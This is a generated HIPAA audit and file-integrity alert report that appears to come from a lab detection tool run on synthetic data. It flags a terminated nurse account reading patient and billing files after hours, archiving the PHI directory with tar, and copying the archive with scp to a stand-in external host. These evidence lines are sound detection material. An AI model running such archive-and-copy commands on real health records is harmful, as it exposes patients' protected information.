# Healthcare Linux Audit & File Integrity Report

- **Dataset:** incident
- **Generated:** 2026-12-09T20:11:13.675203+00:00
- **Events analyzed:** 49
- **Alerts:** 50 (6 Critical)

## Alerts by severity

- Critical: 6
- High: 44

## Alerts by rule

- R1_AFTER_HOURS_PHI: 40 — 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)
- R2_BULK_PHI_READ: 1 — 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)
- R3_TERMINATED_USER: 3 — 45 CFR 164.308(a)(3)(ii)(C), 45 CFR 164.312(a)(1), 45 CFR 164.312(b)
- R4_FAILED_LOGIN_BURST: 1 — 45 CFR 164.308(a)(5)(ii)(C), 45 CFR 164.312(d), 45 CFR 164.312(b)
- R5_FIM_CHANGE: 3 — 45 CFR 164.312(c)(1), 45 CFR 164.312(c)(2), 45 CFR 164.312(b)
- R6_PHI_EXPORT_TOOL: 2 — 45 CFR 164.312(e)(1), 45 CFR 164.312(b), 45 CFR 164.312(a)(1)

## Alerts

### [Critical] Terminated user activity (R3_TERMINATED_USER)

- Time: 2026-12-08T02:00:00+00:00
- User: mlee
- Detail: mlee (terminated 2026-11-28) performed 7 login event(s) on 2026-12-08.
- HIPAA: 45 CFR 164.308(a)(3)(ii)(C), 45 CFR 164.312(a)(1), 45 CFR 164.312(b)

### [Critical] Bulk PHI read (R2_BULK_PHI_READ)

- Time: 2026-12-08T02:10:00+00:00
- User: mlee
- Detail: mlee read 40 distinct PHI files within 60 minutes (threshold 10).
- Evidence: `40 distinct PHI files in 60 min`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [Critical] Terminated user activity (R3_TERMINATED_USER)

- Time: 2026-12-08T02:10:00+00:00
- User: mlee
- Detail: mlee (terminated 2026-11-28) performed 40 file_open event(s) on 2026-12-08.
- Evidence: `/srv/phi/billing/claim-001.csv, /srv/phi/billing/claim-002.csv, /srv/phi/billing/claim-003.csv`
- HIPAA: 45 CFR 164.308(a)(3)(ii)(C), 45 CFR 164.312(a)(1), 45 CFR 164.312(b)

### [Critical] Terminated user activity (R3_TERMINATED_USER)

- Time: 2026-12-08T03:10:00+00:00
- User: mlee
- Detail: mlee (terminated 2026-11-28) performed 2 execve event(s) on 2026-12-08.
- Evidence: `tar`
- HIPAA: 45 CFR 164.308(a)(3)(ii)(C), 45 CFR 164.312(a)(1), 45 CFR 164.312(b)

### [Critical] PHI export tool executed (R6_PHI_EXPORT_TOOL)

- Time: 2026-12-08T03:10:00+00:00
- User: mlee
- Detail: mlee ran 'tar -czf /tmp/export.tar.gz /srv/phi' with a PHI path argument.
- Evidence: `tar -czf /tmp/export.tar.gz /srv/phi`
- HIPAA: 45 CFR 164.312(e)(1), 45 CFR 164.312(b), 45 CFR 164.312(a)(1)

### [Critical] PHI file modified (R5_FIM_CHANGE)

- Time: 2026-12-09T20:11:13.515635+00:00
- User: unknown
- Detail: PHI file phi/patients/PAT-0003/record.txt hash differs from baseline.
- Evidence: `modified: phi/patients/PAT-0003/record.txt`
- HIPAA: 45 CFR 164.312(c)(1), 45 CFR 164.312(c)(2), 45 CFR 164.312(b)

### [High] Failed login burst (R4_FAILED_LOGIN_BURST)

- Time: 2026-12-08T02:00:00+00:00
- User: mlee
- Detail: mlee had 6 failed logins within 10 minutes (threshold 5).
- Evidence: `6 failed logins in 10 min from 10.0.0.99`
- HIPAA: 45 CFR 164.308(a)(5)(ii)(C), 45 CFR 164.312(d), 45 CFR 164.312(b)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:10:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0001/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:11:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0002/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:12:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0003/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:13:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0004/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:14:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0005/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:15:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0006/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:16:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0007/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:17:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0008/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:18:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0009/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:19:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0010/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:20:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0011/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:21:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0012/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:22:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0013/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:23:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0014/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:24:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0015/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:25:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0016/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:26:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0017/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:27:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0018/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:28:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0019/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:29:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0020/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:30:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0021/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:31:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0022/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:32:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0023/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:33:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0024/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:34:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0025/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:35:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0026/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:36:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0027/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:37:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0028/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:38:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0029/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:39:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/patients/PAT-0030/record.txt`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:40:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/billing/claim-001.csv`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:41:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/billing/claim-002.csv`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:42:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/billing/claim-003.csv`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:43:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/billing/claim-004.csv`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:44:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/billing/claim-005.csv`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:45:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/radiology/image-001.dcm`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:46:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/radiology/image-002.dcm`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:47:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/radiology/image-003.dcm`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:48:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/radiology/image-004.dcm`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] After-hours PHI access (R1_AFTER_HOURS_PHI)

- Time: 2026-12-08T02:49:00+00:00
- User: mlee
- Detail: mlee (Registered Nurse) accessed PHI outside assigned shift 07:00-19:00.
- Evidence: `/srv/phi/radiology/image-005.dcm`
- HIPAA: 45 CFR 164.312(b), 45 CFR 164.312(a)(1), 45 CFR 164.308(a)(1)(ii)(D)

### [High] PHI export tool executed (R6_PHI_EXPORT_TOOL)

- Time: 2026-12-08T03:15:00+00:00
- User: mlee
- Detail: mlee ran 'scp /tmp/export.tar.gz external@example.invalid:/tmp/' within 60 minutes of accessing PHI.
- Evidence: `scp /tmp/export.tar.gz external@example.invalid:/tmp/`
- HIPAA: 45 CFR 164.312(e)(1), 45 CFR 164.312(b), 45 CFR 164.312(a)(1)

### [High] PHI file deleted (R5_FIM_CHANGE)

- Time: 2026-12-09T20:11:13.515635+00:00
- User: unknown
- Detail: PHI file phi/patients/PAT-0007/record.txt present in baseline is missing.
- Evidence: `deleted: phi/patients/PAT-0007/record.txt`
- HIPAA: 45 CFR 164.312(c)(1), 45 CFR 164.312(c)(2), 45 CFR 164.312(b)

### [High] Unknown file added (R5_FIM_CHANGE)

- Time: 2026-12-09T20:11:13.515635+00:00
- User: unknown
- Detail: Untracked file phi/patients/UNKNOWN-export.txt appeared in monitored tree.
- Evidence: `added: phi/patients/UNKNOWN-export.txt`
- HIPAA: 45 CFR 164.312(c)(1), 45 CFR 164.312(c)(2), 45 CFR 164.312(b)

## File integrity

- Baseline files: 14
- Current files: 14
- Changes: 3

- modified: `phi/patients/PAT-0003/record.txt`
- deleted: `phi/patients/PAT-0007/record.txt`
- added: `phi/patients/UNKNOWN-export.txt`

_Synthetic lab data only. Control mappings are not an audit and this tool does not confer HIPAA compliance._
